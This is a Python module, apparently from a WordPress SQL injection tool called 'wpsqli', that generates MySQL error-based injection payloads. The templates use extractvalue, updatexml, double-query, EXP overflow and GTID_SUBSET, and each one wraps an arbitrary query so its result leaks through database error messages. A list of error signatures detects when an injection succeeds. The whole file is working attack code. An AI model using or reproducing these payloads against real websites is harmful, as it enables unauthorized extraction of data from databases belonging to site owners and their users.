"""Error-based payloads — leverage MySQL functions that leak data via errors."""
from wpsqli.payloads.base import BasePayloadFactory, Payload, PayloadSet


class ErrorPayloads(BasePayloadFactory):
    technique = "error"

    ERROR_SIGNATURES = [
        "You have an error in your SQL syntax",
        "Warning: mysql_",
        "MySQLSyntaxErrorException",
        "valid MySQL result",
        "WordPress database error",
        "Duplicate entry",
        "XPATH syntax error",
    ]

    def build(self, query="version()", **_):
        ps = PayloadSet(technique="error")
        templates = [
            # extractvalue
            f"' AND extractvalue(1,concat(0x7e,({query})))-- -",
            # updatexml
            f"' AND updatexml(1,concat(0x7e,({query})),1)-- -",
            # double-query
            f"' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(({query}),"
            f"FLOOR(RAND()*2))x FROM information_schema.tables GROUP BY x)a)-- -",
            # exp overflow (older MySQL)
            f"' AND EXP(~(SELECT * FROM (SELECT {query})x))-- -",
            # geometry
            f"' AND GTID_SUBSET(({query}),0)-- -",
        ]
        for t in templates:
            ps.items.append(Payload(
                raw=t, technique="error",
                description="Error-based extraction",
                expected_marker="~",
            ))
        return ps
